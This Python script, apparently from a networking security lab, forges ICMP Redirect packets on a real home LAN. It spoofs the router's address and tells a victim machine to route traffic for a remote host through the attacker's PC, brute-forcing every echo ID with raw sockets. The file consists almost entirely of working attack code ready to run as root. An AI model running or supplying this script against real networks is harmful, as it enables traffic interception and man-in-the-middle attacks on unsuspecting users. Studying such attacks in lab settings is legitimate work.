#!/usr/bin/env python3
"""
ICMP Redirect demonstration for a REAL two-device home LAN (not Mininet).

Fill in the four addresses below before running, then see README.md in this
folder for the full step-by-step sequence.

Unlike the Mininet lab (which had two routers, R1 and R2, to create a
legitimate "better path" scenario), a normal home LAN only has one router.
That actually makes this simpler: there is no competing legitimate redirect
to race against, so GATEWAY_IP below is just your real router's address --
impersonated directly, not a second hop.

Run as root on the ATTACKER machine, while the VICTIM machine is actively
pinging REMOTE_IP (a single-shot ping is not enough -- its socket closes
before the brute force below can land):
  sudo python3 icmp_redirect_real_lan.py
"""

import socket
import struct

ATTACKER_IP = "192.168.1.118"   # friend's PC -- now the attacker
VICTIM_IP = "192.168.1.112"     # your PC -- now the victim
GATEWAY_IP = "192.168.1.1"    # your real router's IP (the "default via" address)
REMOTE_IP = "8.8.8.8"     # any address outside the LAN, e.g. "8.8.8.8"


def checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def ip_header(src: str, dst:                  str, total_len: int, proto: int) -> bytes:
    fields = (0x45, 0, total_len, 1, 0, 64, proto, 0,
              socket.inet_aton(src), socket.inet_aton(dst))
    packed = struct.pack("!BBHHHBBH4s4s", *fields)
    chksum = checksum(packed)
    return struct.pack("!BBHHHBBH4s4s", *fields[:7], chksum, *fields[8:])


def build_redirect(icmp_id: int) -> bytes:
    # RFC 792 redirect payload: original IP header + first 8 payload bytes.
    quoted_ip = ip_header(VICTIM_IP, REMOTE_IP, 28, socket.IPPROTO_ICMP)
    quoted_icmp_noseq = struct.pack("!BBHHH", 8, 0, 0, icmp_id, 1)
    quoted_icmp = struct.pack("!BBHHH", 8, 0, checksum(quoted_icmp_noseq), icmp_id, 1)
    quoted = quoted_ip + quoted_icmp

    body_nochk = struct.pack("!BBH4s", 5, 1, 0, socket.inet_aton(ATTACKER_IP)) + quoted
    icmp_chksum = checksum(body_nochk)
    outer_icmp = struct.pack("!BBH4s", 5, 1, icmp_chksum, socket.inet_aton(ATTACKER_IP)) + quoted

    outer_ip = ip_header(GATEWAY_IP, VICTIM_IP, 20 + len(outer_icmp), socket.IPPROTO_ICMP)
    return outer_ip + outer_icmp


def main() -> None:
    for name, value in (("ATTACKER_IP", ATTACKER_IP), ("VICTIM_IP", VICTIM_IP),
                         ("GATEWAY_IP", GATEWAY_IP), ("REMOTE_IP", REMOTE_IP)):
        if value == "CHANGE_ME":
            raise SystemExit(f"Set {name} at the top of this script before running.")

    print("[*] Redirect packet fields:")
    print(f"    outer src (spoofed as router) = {GATEWAY_IP}")
    print(f"    outer dst (victim)            = {VICTIM_IP}")
    print("    ICMP type/code                = 5 / 1 (Redirect, Host)")
    print(f"    proposed new gateway          = {ATTACKER_IP}")
    print(f"    redirected destination        = {REMOTE_IP}")
    print("[*] brute-forcing quoted Echo Request id (0-65535)...")

    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    for icmp_id in range(65536):
        sock.sendto(build_redirect(icmp_id), (VICTIM_IP, 0))

    print("[+] forged ICMP Redirects transmitted")


if __name__ == "__main__":
    main()
